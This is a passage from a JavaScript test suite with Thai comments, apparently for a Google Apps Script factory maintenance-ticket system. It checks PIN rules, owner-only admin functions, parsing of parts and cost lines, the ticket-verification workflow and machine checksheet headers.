  assert.strictEqual(w("846203"), "", "เลขสุ่ม 6 หลัก ใช้ได้");
  assert.strictEqual(w("84620391"), "", "8 หลักก็ได้");
  assert.ok(w("1234"), "4 หลักสั้นไป");
  assert.ok(w("12345"), "5 หลักก็ยังสั้น");
  assert.ok(w("123456789"), "9 หลักยาวเกิน");
  assert.ok(w("84620a"), "มีตัวอักษรไม่ได้");
  assert.ok(w("111111"), "เลขซ้ำล้วน");
  assert.ok(w("123456"), "เรียงขึ้น");
  assert.ok(w("987654"), "เรียงลง");
  assert.strictEqual(w("123457"), "", "เกือบเรียงแต่ไม่เรียง — ผ่าน");

  /* ด่านตรวจ PIN ต้องอยู่ในกิ่ง "ยังไม่เคยตั้ง" เท่านั้น
     ถ้าหลุดออกมาครอบทั้งฟังก์ชัน ช่างทุกคนที่ใช้ PIN สี่หลักจะเข้าระบบไม่ได้อีกเลย */
  const code = fs.readFileSync("gas/Code.gs", "utf8");
  const login = code.slice(code.indexOf("function apiLogin("), code.indexOf("function resetPin("));
  const guard = login.indexOf("pinTooWeak_(pin)");
  const firstTime = login.indexOf("if (!stored) {");
  const compare = login.indexOf("safeEqual_(hashPin_(pin, salt), stored)");
  assert.ok(guard > firstTime && guard < compare,
    "การตรวจความแข็งของ PIN ต้องอยู่เฉพาะกิ่งตั้งใหม่ — ไม่งั้นคนเก่าเข้าไม่ได้");
  assert.ok(/if \(weak\) throw/.test(login),
    "เจอ PIN อ่อนแล้วต้องโยนทิ้ง ไม่ใช่คำนวณไว้เฉย ๆ แล้วบันทึกต่อ");
  assert.ok(/isActive_\(rows\[i\]\[US\.ACTIVE\]\)/.test(login),
    'ช่อง "ใช้งาน" เป็นคำว่า "ไม่" ก็ต้องกันได้ ไม่ใช่เฉพาะ false');
}


/* ═══ fillMachineOwners() — งานครั้งเดียว แต่เขียนทับข้อมูลคนอื่นได้ ═══
   เคยทำทะเบียนพังมาแล้วครั้งหนึ่งตอนคลิกผิดช่อง — ครั้งนี้จึงต้องมีเทสต์ */
{
  const gas = {};
  vm.runInNewContext(fs.readFileSync("gas/Code.gs", "utf8"), gas);
  gas.Logger = { log: () => {} };
  gas.clearCache = () => {};
  const who = (active) => ({ getActiveUser: () => ({ getEmail: () => active }), getEffectiveUser: () => ({ getEmail: () => "owner@x" }) });

  /* ฟังก์ชันที่ไม่ลงท้าย _ หน้าเว็บเรียกผ่าน google.script.run ได้โดยไม่ต้องมี token
     ผู้ไม่ล็อกอิน/คนอื่นต้องถูกปฏิเสธ ก่อนแตะชีตใดๆ — เจ้าของจาก editor ต้องผ่าน */
  gas.sheet_ = () => { throw new Error("ห้ามแตะชีต"); };
  ["", "someone@x"].forEach((a) => {
    gas.Session = who(a);
    ["resetPin", "setup", "upgradeSheet", "setupTriggers", "seedHolidays", "importHolidaysFromGoogle", "removePlannedPm", "fillMachineOwners", "importLegacyApply", "testLine"].forEach((fn) =>
      assert.throws(() => gas[fn]("admin@x", "x"), /เฉพาะเจ้าของสคริปต์/, fn + " ต้องปฏิเสธผู้ที่ไม่ใช่เจ้าของ (" + (a || "ไม่ล็อกอิน") + ")"));
  });
  gas.Session = who("owner@x");

  const HEAD = ["รหัสเครื่อง", "ชื่อเครื่องจักร", "ผู้ดูแล"];
  const rows = [
    HEAD,
    ["A1", "Extrusion 1 - 80", "EXT"],       // มีค่าอยู่แล้ว และไม่อยู่ในรายการ
    ["A2", "Powder mill", ""],
    ["A3", "Exhaust fan-UV1", ""],
    ["A4", "Arm saw", "SLOT"],               // มีคนกรอกไว้แล้ว ห้ามทับ
    ["A5", "เครื่องที่ไม่อยู่ในรายการ", ""],
  ];
  const wrote = [];
  gas.sheet_ = () => ({
    getDataRange: () => ({ getValues: () => rows }),
    getRange: (r, c) => ({ setValue: (v) => { wrote.push([r, c, v]); rows[r - 1][c - 1] = v; } }),
  });

  const msg = gas.fillMachineOwners();

  assert.strictEqual(J(wrote), J([[3, 3, "EXT"], [4, 3, "UV"]]),
    "เติมเฉพาะช่องว่าง และต้องเป็นแถวของชื่อนั้นจริง");
  assert.strictEqual(rows[4][2], "SLOT", "ของที่มีคนกรอกไว้แล้วห้ามเขียนทับ");
  assert.ok(msg.indexOf("Arm saw") > -1, "ตัวที่ข้ามต้องรายงาน ไม่ใช่เงียบไป");
  assert.ok(/✗ Wpc crusher/.test(msg), "ชื่อในตารางที่หาไม่เจอในทะเบียนต้องฟ้อง");
  assert.ok(!/✗ Powder mill/.test(msg),
    "เครื่องที่เติมสำเร็จแล้วต้องไม่ขึ้นว่าหาไม่เจอ");

  // รันซ้ำแล้วต้องไม่เขียนอะไรเพิ่ม
  wrote.length = 0;
  gas.fillMachineOwners();
  assert.strictEqual(wrote.length, 0, "รันซ้ำต้องไม่เขียนซ้ำ");

  /* ค่าทุกตัวต้องเป็นสถานีที่มีอยู่จริง — พิมพ์ผิดตัวเดียวก็เงียบหาย */
  const USED = ["EXT", "UV", "SLOT", "XPE", "MT"];
  Object.keys(gas.OWNER_FILL).forEach((k) => {
    assert.ok(USED.includes(gas.OWNER_FILL[k]), `${k}: สถานี "${gas.OWNER_FILL[k]}" ไม่มีในระบบ`);
  });
  assert.strictEqual(Object.keys(gas.OWNER_FILL).length, 12, "มี 12 เครื่องที่รออยู่");
}

/* ═══ อะไหล่หลายรหัสต่อหนึ่งใบ (parseParts_ / partsText_ ใน Code.gs) ═══
   รหัสอะไหล่ของจริงมีทั้งขีด ทั้งตัวอักษรปนตัวเลข และบางตัวลงท้ายด้วยตัวเลข
   ซึ่งเป็นจุดที่ regex พังได้ง่ายที่สุด — "60002048M006-0005 x 2" ต้องไม่ถูกหั่นผิดที่ */
{
  const gas = {};
  vm.runInNewContext(fs.readFileSync("gas/Code.gs", "utf8"), gas);
  const { parseParts_, partsText_, PARTS_MAX } = gas;
  const J = JSON.stringify;

  assert.strictEqual(J(parseParts_("60002048M006-0005 x 2")),
    J([{ code: "60002048M006-0005", qty: 2 }]),
    "รหัสที่ลงท้ายด้วยตัวเลขห้ามถูกตัดรวมกับจำนวน");

  assert.strictEqual(J(parseParts_("A-1 x 2\nB-2 X 1\nC-3 × 0.5")),
    J([{ code: "A-1", qty: 2 }, { code: "B-2", qty: 1 }, { code: "C-3", qty: 0.5 }]),
    "หลายบรรทัด · x ตัวใหญ่ · × ของไทย และจำนวนทศนิยม (น้ำมัน 0.5 ลิตร)");

  /* ขนาดซีล/โอริง/สายพาน เขียนเป็น AxBxC เป็นเรื่องปกติ ของเดิมอ่าน
     "Oil seal TC 35x52x7" เป็นรหัส "Oil seal TC 35x52" จำนวน 7
     ซีลตัวเดียวกลายเป็นเจ็ดตัวในแผ่นที่คลังเอาไปตัดสต๊อก — ต้องไม่ผ่าน
     เพราะบรรทัดนั้นไม่ได้บอกจำนวนมาจริง ๆ */
  assert.throws(() => parseParts_("Oil seal TC 35x52x7"), /ผิดรูปแบบ/,
    "บรรทัดที่ไม่มีจำนวน ห้ามถูกอ่านว่าเลขขนาดคือจำนวน");
  assert.strictEqual(J(parseParts_("Oil seal 35x52x7 x 1")),
    J([{ code: "OIL SEAL 35X52X7", qty: 1 }]),
    "ขนาดอยู่ในรหัสได้ ถ้าตัวคั่นจริงมีเว้นวรรคนำหน้า");
  assert.strictEqual(J(parseParts_("สายพาน 2x4 x 10")),
    J([{ code: "สายพาน 2X4", qty: 10 }]), "ของไทยปนเลขขนาดก็ต้องอ่านถูก");

  /* Number() เขียน 1e21 กลับเป็น "1e+21" ซึ่ง regex อ่านไม่ออก
     = server เขียนข้อความที่ตัวเองอ่านไม่ได้ลงชีต แล้วแก้ใบนั้นครั้งหน้าไม่ได้อีก */
  assert.throws(() => parseParts_("A-1 x 100000000000000000000000"), /ไม่สมเหตุสมผล/);
  assert.throws(() => parseParts_("A-1 x 0.0000001"), /ไม่สมเหตุสมผล/);

  assert.strictEqual(J(parseParts_("")), J([]), "ค่าว่างคือลบรายการทั้งหมด ไม่ใช่ error");
  assert.strictEqual(J(parseParts_(null)), J([]));
  assert.strictEqual(J(parseParts_("\n\n  \n")), J([]), "บรรทัดเปล่าต้องถูกข้าม");

  assert.throws(() => parseParts_("ลูกปืน 6204"), /ผิดรูปแบบ/,
    "ไม่มีจำนวนต้องฟ้อง ไม่ใช่เดาให้เป็น 1");
  assert.throws(() => parseParts_("A-1 x 0"), /มากกว่า 0/);
  assert.throws(() => parseParts_("x 3"), /รหัสอะไหล่/);
  assert.throws(() => parseParts_("A-1 x 1\na-1 x 2"), /ซ้ำกัน/,
    "รหัสซ้ำต่างตัวพิมพ์ก็คือซ้ำ — คงเหลือใน ERP จะถูกหักสองรอบ");

  const many = Array.from({ length: PARTS_MAX + 1 }, (_, i) => `P${i} x 1`).join("\n");
  assert.throws(() => parseParts_(many), /ไม่เกิน/);
  assert.strictEqual(parseParts_(many.split("\n").slice(0, PARTS_MAX).join("\n")).length, PARTS_MAX,
    "เท่ากับเพดานพอดีต้องผ่าน");

  // เขียนกลับต้องเป็นรูปแบบเดียวเสมอ แล้ว parse ซ้ำได้ค่าเดิม
  const t = partsText_(parseParts_("a-1   X   2\n  b-2 × 3  "));
  assert.strictEqual(t, "A-1 x 2\nB-2 x 3",
    "ช่องว่างเกินกับตัวพิมพ์เล็กต้องถูกบีบเป็นรูปแบบเดียวตั้งแต่ตอนเก็บ — " +
    "ไม่งั้นลูกปืนตัวเดียวแตกเป็นหลายรหัสแบบที่ชื่อเครื่องจักรเคยแตก 117 แบบ");
  assert.strictEqual(J(parseParts_(t)), J(parseParts_("A-1 x 2\nB-2 x 3")), "parse ซ้ำได้ค่าเดิม");
}

/* ═══ ปิดงานต้องผ่านการตรวจรับเท่านั้น ═══
   ช่างที่ล็อกอินแล้วยิง apiUpdateTicket ตรง ๆ เคยตั้งสถานะ "ซ่อมเสร็จสมบูรณ์" เองได้
   ข้ามขั้นตอนที่ฝ่ายผลิตเซ็นรับงาน แล้วบันทึกการตรวจรับทั้งชุดกลายเป็นของปลอม
   เทียบระดับซอร์ส เพราะเส้นทางจริงต้องมีทั้งชีตและ token ถึงจะรันได้ */
{
  const gas = fs.readFileSync("gas/Code.gs", "utf8");
  const fn = gas.slice(gas.indexOf("function apiUpdateTicket"),
                       gas.indexOf("function apiBulkUpdate"));
  assert.ok(/changes\.status === STATUS_DONE/.test(fn) && /throw/.test(fn),
    "apiUpdateTicket ต้องปฏิเสธการตั้งสถานะปิดงานเอง");

  // ทางเดียวที่ตั้ง STATUS_DONE ได้ต้องอยู่ใน apiVerifyTicket และ server เป็นคนตั้งเอง
  // apiVerifyTicket อยู่หลัง apiUpdateTicket ในไฟล์ ตัดไปข้างหน้าเอา
  const vs = gas.indexOf("function apiVerifyTicket");
  const vf = gas.slice(vs, vs + 4000);
  assert.ok(/safe\.status = STATUS_DONE/.test(vf),
    "apiVerifyTicket ต้องเป็นที่เดียวที่ตั้งสถานะปิดงาน");

  const app = fs.readFileSync("gas/app.html", "utf8");
  const ap = app.slice(app.indexOf("function approve(id)"), app.indexOf("function reject(id)"));
  assert.ok(/verify:\s*true/.test(ap),
    "หน้าจอตรวจรับต้องยิงไปที่ apiVerifyTicket ไม่ใช่ apiUpdateTicket");
}

/* ═══ ชีตพิกัดทรงกว้าง Std.parameter ของโรงงาน ═══
   แถวจริงจากไฟล์ EXT Condition data — EXT1 ไม่มีโซน 6-7 จึงเขียน 0 ไว้
   ถ้าอ่าน 0 เป็นพิกัดจะได้ 0±10 แล้วหน้าจอฟ้องว่าหลุดสเปกทุกแถว ซึ่งแย่กว่าไม่ฟ้องเลย */
{
  const gas = {};
  vm.runInNewContext(fs.readFileSync("gas/Code.gs", "utf8"), gas);
  const { paramStdName_, paramStdWide_ } = gas;

  assert.strictEqual(paramStdName_("STD Z1"), "ZONE 1", "ชื่อในชีตพิกัดต้องแปลงให้ตรงชีตบันทึก");
  assert.strictEqual(paramStdName_("STD T-Die Z3"), "MOLD 3");
  assert.strictEqual(paramStdName_("std t die z7"), "MOLD 7", "ตัวพิมพ์เล็กกับเว้นวรรคก็ต้องได้");
  assert.strictEqual(paramStdName_("STD FEED"), "FEED", "ชื่ออื่นแค่ตัด STD ออก");

  const raw = ["Machine", "STD Z1", "STD Z2", "STD Z6", "STD T-Die Z1", "หมายเหตุ"];
  const rows = [
    ["EXT3", 195, 200, 180, 200, "บวก - ลบ ไม่เกิน 10องศา"],
    ["EXT1", 185, 205, 0, 165, "บวก - ลบ ไม่เกิน 10องศา"],   // Z6 = ไม่มีโซนนี้
    ["", 1, 2, 3, 4, ""],                                      // ไม่มีชื่อเครื่อง = ข้าม
  ];
  const out = paramStdWide_(rows, raw, 0);

  assert.strictEqual(Object.keys(out).sort().join(","), "EXT1,EXT3", "แถวไม่มีชื่อเครื่องต้องถูกข้าม");
  assert.strictEqual(out.EXT3.std["ZONE 1"], 195);
  assert.strictEqual(out.EXT3.std["MOLD 1"], 200, "คอลัมน์ T-Die ต้องไปอยู่ชื่อ MOLD");
  assert.strictEqual(out.EXT3.tol.all, 10, '"บวก - ลบ ไม่เกิน 10องศา" ต้องอ่านเกณฑ์ออกเป็น 10');
  assert.ok(!("ZONE 6" in out.EXT1.std),
    "0 แปลว่าเครื่องรุ่นนี้ไม่มีโซนนั้น ห้ามกลายเป็นพิกัด 0");
  assert.strictEqual(out.EXT1.std["ZONE 6"], undefined);
  assert.strictEqual(out.EXT3.std["ZONE 6"], 180, "เครื่องที่มีโซนนั้นจริงต้องยังได้พิกัด");

  // ชีตที่ไม่มีคอลัมน์ขึ้นต้นด้วย STD เลย = ไม่ใช่ทรงกว้าง ต้องคืนค่าว่าง ไม่ใช่เดามั่ว
  assert.strictEqual(Object.keys(paramStdWide_([["A", 1]], ["Machine", "อะไรสักอย่าง"], 0)).length, 0,
    "ไม่มีคอลัมน์ขึ้นต้นด้วย STD = ไม่ใช่ทรงกว้าง ต้องคืนค่าว่าง ไม่ใช่เดามั่ว");
}


/* ═══ ช่องโหว่ที่เจอตอนผูก machine_down เข้ากับ %Breakdown ═══
   ทั้งสามข้อเป็นกฎที่อ่านจากซอร์สตรง ๆ ได้ ไม่ต้องรันทั้ง Apps Script
   เขียนไว้เพราะทั้งสามข้อ "ยังทำงานได้ปกติ" ตอนที่มันพัง จึงไม่มีอะไรฟ้อง */
{
  const gas = fs.readFileSync("gas/Code.gs", "utf8");
  const html = fs.readFileSync("gas/index.html", "utf8");
  const app = fs.readFileSync("gas/app.html", "utf8");

  /* ฟอร์มแจ้งซ่อมห้ามติ๊ก "เดินต่อได้" ไว้ให้ล่วงหน้า — ค่านี้ตัดใบออกจากตัวเศษ
     ของ %Breakdown คนแจ้งที่ไม่ได้คิดอะไรแล้วกดส่ง จะกดตัวเลขให้ต่ำเกินจริง */
  const radios = html.match(/<input[^>]*name="machine_down"[^>]*>/g) || [];
  assert.strictEqual(radios.length, 2, "ฟอร์มต้องมีตัวเลือกสองตัว");
  assert.ok(!radios.some((r) => /\bchecked\b/.test(r)),
    'ห้ามติ๊กค่าใดไว้ล่วงหน้า — ค่าเริ่มต้นจะกลายเป็นตัวกด %Breakdown ให้ต่ำเกินจริง');
  assert.ok(/machine && !fd\.get\("machine_down"\)/.test(app),
    "หน้าจอต้องกันก่อนส่งเมื่อเลือกเครื่องแล้วแต่ยังไม่ระบุสถานะเครื่อง");
  assert.ok(/if \(machine && !down\)/.test(gas),
    "server ต้องบังคับเองด้วย ไม่ใช่เชื่อหน้าจอ");

  /* ผลการตรวจรับยิงผ่าน apiUpdateTicket ไม่ได้ — ค่าที่มีคำว่า "ส่งกลับ" สั่งล้าง
     completed_at ซึ่งเป็นเงื่อนไขเดียวของประตูกันแก้อะไหล่/ค่าใช้จ่ายย้อนหลัง
     ยิงสองครั้งก็ปลดประตูได้โดยไม่ต้องเป็นหัวหน้างาน */
  const upd = gas.slice(gas.indexOf("function apiUpdateTicket"),
                        gas.indexOf("จัดการงานทีละหลายใบ"));
  assert.ok(/changes\.verification_status !== undefined/.test(upd),
    "apiUpdateTicket ต้องกัน verification_status ไม่ให้ตั้งคำตัดสินเอง");
  assert.ok(/VERIFY_PENDING/.test(upd) && /var VERIFY_PENDING = 'รอตรวจรับ';/.test(gas),
    'ต้องเหลือทางให้ช่างตั้ง "รอตรวจรับ" ตอนส่งงาน ไม่ใช่ปิดทั้งช่อง');

  /* ประตูกันแก้ย้อนหลังต้องครอบ machine_down ด้วย ไม่ใช่แค่อะไหล่กับค่าใช้จ่าย */
  assert.ok(/changes\.machine_down !== undefined\)\) \{/.test(gas.replace(/\s+/g, " ")) ||
            /changes\.machine_down !== undefined/.test(gas),
    "ใบที่ปิดแล้ว ช่างต้องแก้ machine_down ย้อนหลังไม่ได้");

  /* ปลดเครื่องต้องใช้ตัวเดียวกันทั้งสองทาง ไม่งั้นทางที่ไม่มีจะทิ้งเครื่องค้าง "หยุดเสีย" */
  assert.ok(/function releaseMachine_/.test(gas));
  assert.strictEqual((gas.match(/releaseMachine_\(/g) || []).length, 3,
    "ประกาศ 1 + เรียกจากตอนตรวจรับ 1 + เรียกตอนแก้ใบเป็นเดินต่อได้ 1");

  /* ใบที่ระบบเปิดเองต้องส่งค่ามาด้วย ไม่งั้นติดกฎบังคับที่เพิ่งใส่ไป แล้วเปิดใบไม่ได้เลย */
  const auto = (gas.match(/apiCreateTicket\(\{[\s\S]{0,900}?\n  \}\)/g) || []);
  assert.ok(auto.length >= 3, "ต้องเจอจุดที่ระบบเปิดใบเองอย่างน้อยสามจุด");
  auto.forEach((blk, i) => {
    if (/machine_name:/.test(blk) && !/machine_name: ''/.test(blk)) {
      assert.ok(/machine_down:/.test(blk),
        `ใบที่ระบบเปิดเองจุดที่ ${i + 1} ต้องระบุ machine_down มาด้วย`);
    }
  });
}


/* ═══ การ์ด "% การทำ PM" อ่านจากตารางแผนจริง ═══
   เดิมอ่านจากตัวเลขที่คนพิมพ์เองในชีตตั้งค่า ซึ่งเป็นตัวเลขชุดเดียวกับที่ตารางแผนรู้อยู่แล้ว
   ของจริงไม่มีใครมานั่งกรอกซ้ำ การ์ดจึงขึ้น "ยังไม่มีข้อมูล" ทั้งที่แผนกางไว้ครบทั้งเดือน */
{
  const typed = { "2026-10": { workHours: 576, pmPlan: 20, pmDone: 19 },
                  "2026-09": { workHours: 576, pmPlan: 11, pmDone: 11 } };
  const plan  = { "2026-10": { pmPlan: 7, pmDone: 0 } };
  sandbox.setPmCaches(typed, plan);

  const oct = getPM(2026, "10");
  assert.strictEqual(oct.pmPlan, 7, "ตารางแผนต้องชนะตัวเลขที่พิมพ์เอง");
  assert.strictEqual(oct.pmDone, 0);
  assert.strictEqual(oct.pmFromPlan, true, "ต้องบอกได้ว่าเลขนี้มาจากไหน ไม่งั้นหน้าจออธิบายผิด");
  assert.strictEqual(oct.workHours, 576,
    "ชั่วโมงทำงานไม่มีใครในระบบรู้แทนคนได้ ต้องเหลือค่าที่กรอกเองไว้");

  /* เดือนที่ยังไม่มีแผนในตาราง ต้องตกกลับไปใช้ตัวเลขที่กรอกเอง
     ไม่ใช่กลายเป็น 0% ซึ่งอ่านว่า "ทำ PM ไม่ได้สักงาน" ทั้งที่แปลว่า "ยังไม่ได้กางแผน" */
  const sep = getPM(2026, "09");
  assert.strictEqual(sep.pmPlan, 11);
  assert.strictEqual(sep.pmDone, 11);
  assert.ok(!sep.pmFromPlan);

  // ทั้งปี: รวมจากตารางแผนเหมือนกัน และชั่วโมงทำงานยังรวมจากที่กรอกเองทุกเดือน
  const yr = getPM(2026, "");
  assert.strictEqual(yr.pmPlan, 18, "ทั้งปี = ต.ค. 7 จากตาราง + ก.ย. 11 ที่กรอกเองไว้ ไม่ใช่ทิ้ง ก.ย. ไป");
  assert.strictEqual(yr.pmDone, 11, "ก.ย. เสร็จ 11 · ต.ค. ยังไม่ได้ทำ");
  assert.strictEqual(yr.workHours, 1152);

  // ปีที่ไม่มีข้อมูลเลยต้องไม่พัง และต้องไม่แอบนับของปีอื่น
  assert.strictEqual(getPM(2025, "01").pmPlan, undefined);
  assert.strictEqual(Object.keys(getPM(2025, "")).length, 0);
}


/* ═══ ค่าใช้จ่ายแยกเป็นรายการ (parseCosts_ / costsText_ ใน Code.gs) ═══
   ของจริงช่างพิมพ์ราคาลงช่องรายละเอียดอาการเสีย เพราะช่องอะไหล่บังคับรหัส SKU
   ที่คลังต้องมี ส่วนของซื้อจากซัพกับค่าบริการร้านนอกไม่มีรหัสให้กรอก
   คำอธิบายจึงเป็นข้อความอิสระที่มีทั้งช่องว่าง ตัวเลข และตัว x ปนอยู่ */
{
  const gas = {};
  vm.runInNewContext(fs.readFileSync("gas/Code.gs", "utf8"), gas);
  const { parseCosts_, costsText_, costsSum_, COSTS_MAX } = gas;
  const J = JSON.stringify;

  assert.strictEqual(J(parseCosts_("ค่าบริการลับคมใบมีด 6 ใบ = 1200")),
    J([{ note: "ค่าบริการลับคมใบมีด 6 ใบ", amount: 1200 }]),
    "คำอธิบายมีตัวเลขปนได้ ต้องตัดที่ = ตัวสุดท้ายเท่านั้น");

  /* ตัวคั่นของอะไหล่คือ " x " ซึ่งโผล่กลางคำอธิบายค่าใช้จ่ายได้ตลอด
     นี่คือเหตุผลที่ช่องนี้ใช้ = ไม่ใช่ x — เคยพลาดกับ "Oil seal TC 35x52x7" มาแล้ว */
  assert.strictEqual(J(parseCosts_("Oil seal 60*90*12 x 2 ตัว = 320")),
    J([{ note: "Oil seal 60*90*12 x 2 ตัว", amount: 320 }]));

  // คัดลอกยอดมาจากใบเสนอราคาแล้วมีจุลภาคติดมา ต้องรับได้ ไม่ใช่เด้ง error ใส่คนกรอกถูก
  assert.strictEqual(parseCosts_("ใบโปรไฟล์ 1 ใบ = 6,840")[0].amount, 6840);
  assert.strictEqual(parseCosts_("ค่าขนส่ง = 107.50")[0].amount, 107.5);

  // หลายบรรทัด + บวกยอด
  const many = parseCosts_("ใบมีดตัดตรง 1 ใบ = 1260\nใบโปรไฟล์ 1 ใบ = 6,840");
  assert.strictEqual(many.length, 2);
  assert.strictEqual(costsSum_(many), 8100, "ยอดรวมต้องเป็นผลบวกของรายการย่อย");

  // เขียนกลับเป็นรูปแบบเดียวเสมอ — จุลภาคหายไป อ่านซ้ำแล้วต้องได้ของเดิม
  assert.strictEqual(costsText_(many), "ใบมีดตัดตรง 1 ใบ = 1260\nใบโปรไฟล์ 1 ใบ = 6840");
  assert.strictEqual(costsSum_(parseCosts_(costsText_(many))), 8100, "อ่านกลับแล้วยอดต้องไม่เพี้ยน");

  // บรรทัดว่างข้ามไป ไม่ใช่ error
  assert.strictEqual(parseCosts_("\n\nค่าแรง = 500\n\n").length, 1);
  assert.strictEqual(parseCosts_("").length, 0);
  assert.strictEqual(parseCosts_(null).length, 0);

  // ไม่มีตัวคั่น = คนกรอกผิดช่อง ต้องฟ้อง ไม่ใช่เก็บเป็นยอด 0 เงียบ ๆ
  assert.throws(() => parseCosts_("ค่าบริการลับคม 1200"), /ผิดรูปแบบ/);
  assert.throws(() => parseCosts_("ค่าแรง = abc"), /ผิดรูปแบบ/);
  assert.throws(() => parseCosts_("ค่าแรง ="), /ผิดรูปแบบ/);
  assert.throws(() => parseCosts_("= 500"), /ผิดรูปแบบ/, "ไม่มีคำอธิบาย = ไม่รู้ว่าจ่ายค่าอะไร");
  assert.throws(() => parseCosts_("ค่าแรง = 1000000000"), /ไม่สมเหตุสมผล/);

  const over = Array.from({ length: COSTS_MAX + 1 }, (_, i) => `x${i} = 1`).join("\n");
  assert.throws(() => parseCosts_(over), new RegExp("ไม่เกิน " + COSTS_MAX));

  /* ยอดรวมต้องถูกบวกที่ server ไม่ใช่รับจากหน้าเว็บ — เหตุผลเดียวกับ repair_minutes
     ใบที่รายการย่อยกับยอดรวมไม่ตรงกัน คือเลขที่ไม่มีใครกล้าใช้ในที่ประชุม */
  const src = fs.readFileSync("gas/Code.gs", "utf8");
  assert.ok(/work\.cost = costsSum_\(costItems\)/.test(src),
    "updateTicketInternal_ ต้องบวกยอดเอง ไม่ใช่เชื่อ cost ที่หน้าเว็บส่งมา");
  assert.ok(/changes\.cost_items !== undefined/.test(src),
    "ประตูกันแก้ย้อนหลังต้องครอบ cost_items ด้วย ไม่งั้นแก้ยอดเลี่ยงประตูได้");

  /* หน้าจอกับ server ต้องอ่านรูปแบบเดียวกัน ไม่งั้นยอดที่หน้าจอบวกให้ดู
     ไม่ใช่ยอดที่ถูกเขียนลงชีต ซึ่งแย่กว่าไม่โชว์ยอดเลย */
  const app = fs.readFileSync("gas/app.html", "utf8");
  const cli = app.match(/function costList\(text\)[\s\S]*?const m = s\.match\((\/.*?\/)\);/);
  const srv = src.match(/function parseCosts_[\s\S]*?var m = s\.match\((\/.*?\/)\);/);
  assert.ok(cli && srv, "หา regex ของ costList / parseCosts_ ไม่เจอ");
  assert.strictEqual(cli[1], srv[1],
    "costList กับ parseCosts_ ต้องใช้กฎเดียวกันเป๊ะ ๆ — คนละกฎเมื่อไหร่ " +
    "ยอดที่หน้าจอบวกให้ดูจะไม่ใช่ยอดที่ถูกเขียนลงชีต");
}


/* ═══ สองข้อที่เจอตอนลองกดเพิ่ม/ลบจริงบนหน้าทดสอบที่ประกอบจากโค้ดจริง ═══ */
{
  const app = fs.readFileSync("gas/app.html", "utf8");
  const src = fs.readFileSync("gas/Code.gs", "utf8");

  /* ช่องเงินที่เว้นว่างไว้เคยกลายเป็น "ค่าแรง = 0" แล้วบันทึกผ่านฉลุย
     คอมเมนต์ข้างบนมันเขียนไว้เองว่าให้ server เป็นคนตรวจ แต่ Number(amt) || 0
     แปลงค่าว่างเป็นศูนย์ไปก่อนแล้ว server จึงไม่มีอะไรให้ทัก */
  const rows = app.match(/function costRowsText\(\)[\s\S]*?\n\}/);
  assert.ok(rows, "หา costRowsText ไม่เจอ");
  assert.ok(!/Number\(amt\)\s*\|\|\s*0/.test(rows[0]),
    "ห้ามแปลงช่องเงินว่างเป็น 0 — ต้องส่งดิบไปให้ parseCosts_ ตีกลับว่าบรรทัดไหนยังไม่ได้ใส่เงิน");
  assert.ok(/\$\{note\} = \$\{amt\}/.test(rows[0]), "ต้องส่งเลขดิบตามที่กรอก");

  const gas = {};
  vm.runInNewContext(src, gas);
  assert.throws(() => gas.parseCosts_("ค่าแรง = "), /ผิดรูปแบบ/,
    "บรรทัดที่มีคำอธิบายแต่ไม่มีจำนวนเงิน ต้องถูกตีกลับ");

  /* ลบรายการย่อยออกหมดแล้วยอดรวมค้างยอดเดิมไว้ = ตัวเลขที่ไม่ได้อ้างอิงอะไรอีกแล้ว
     แต่ใบที่ไม่เคยมีรายการย่อยเลย ยอดก้อนเดียวของมันยังเป็นของจริง ห้ามล้าง */
  const upd = src.slice(src.indexOf("function updateTicketInternal_"));
  const branch = upd.slice(upd.indexOf("else if (work.cost_items !== undefined"));
  assert.ok(branch.startsWith("else if (work.cost_items !== undefined && String(getVal('cost_items')"),
    "เงื่อนไขต้องเช็คทั้งค่าที่ส่งมาและค่าเดิมในแถว");
  assert.ok(branch.slice(0, 600).includes("work.cost = 0"),
    "ลบรายการย่อยออกหมดต้องล้างยอดเป็น 0 เฉพาะใบที่เคยมีรายการย่อยเท่านั้น");
}


/* ═══ เช็คชีตของเครื่องจักรรอง — ปั๊มลม และห้องอินเวอร์เตอร์โซล่าเซลล์ ═══
   หัวคอลัมน์ข้างล่างคัดมาจากไฟล์คำตอบจริง ไม่ได้แต่งขึ้น
   ฟอร์มสองใบนี้ไม่เข้าแม่พิมพ์ "หนึ่งแถว = หนึ่งเครื่อง" ที่ฟอร์มสายผลิตใช้ */
{
  const gas = {};
  vm.runInNewContext(fs.readFileSync("gas/Code.gs", "utf8"), gas);
  /* dayKey_ เรียกของสองตัวนี้ของ Apps Script — ใส่ตัวแทนให้พอทำงานในเทสต์ */
  gas.Session = { getScriptTimeZone: () => "Asia/Bangkok" };
  gas.Utilities = { formatDate: (d) =>
    [d.getFullYear(), String(d.getMonth() + 1).padStart(2, "0"),
     String(d.getDate()).padStart(2, "0")].join("-") };
  const { checkMeta_, checkMapMachine_, checkItemHead_ } = gas;

  /* ── ปั๊มลม: ชื่อคอลัมน์คือ "เครื่องที่เข้าตรวจสอบ" ไม่ใช่ "เครื่องจักร" ── */
  const airHead = ["ประทับเวลา", "คำถามไม่ระบุชื่อ", "วันที่ตรวจสอบ", "กะการทำงาน",
    "ช่างซ่อมบำรุง", "เครื่องที่เข้าตรวจสอบ",
    "รายการตรวจสอบ ปั๊มลม 40 แรง ROTORCOMP [ระดับน้ำมันปกติ]",
    "สถานะเครื่องจักรอุปกรณ์"];
  const am = checkMeta_(airHead);
  assert.strictEqual(am.machine, 5, '"เครื่องที่เข้าตรวจสอบ" ต้องถูกอ่านเป็นคอลัมน์ชื่อเครื่อง');
  assert.strictEqual(am.by, 4, '"ช่างซ่อมบำรุง" คือคนตรวจของฟอร์มเครื่องจักรรอง');
  assert.strictEqual(am.status, 7);

  /* ── ห้องอินเวอร์เตอร์: ไม่มีคอลัมน์ชื่อเครื่องเลย ──
     ของเดิมไปคว้า "สถานะเครื่องจักรอุปกรณ์" มาเป็นชื่อเครื่อง เพราะมีคำว่า
     "เครื่องจักร" อยู่ข้างใน แล้วหน้าจอขึ้นว่าเครื่องชื่อ "ปกติ" กับ "ผิดปกติ" */
  const invHead = ["ประทับเวลา", "คำถามไม่ระบุชื่อ", "วันที่ตรวจสอบ", "กะการทำงาน",
    "ตู้ควบคุมระบบ [ไฟสถานะปกติ]", "ช่างซ่อมบำรุง", "สถานะเครื่องจักรอุปกรณ์"];
  const im = checkMeta_(invHead);
  assert.strictEqual(im.machine, -1,
    'คอลัมน์ "สถานะเครื่องจักรอุปกรณ์" ไม่ใช่ชื่อเครื่อง ห้ามถูกจับมาเป็นชื่อเครื่อง');
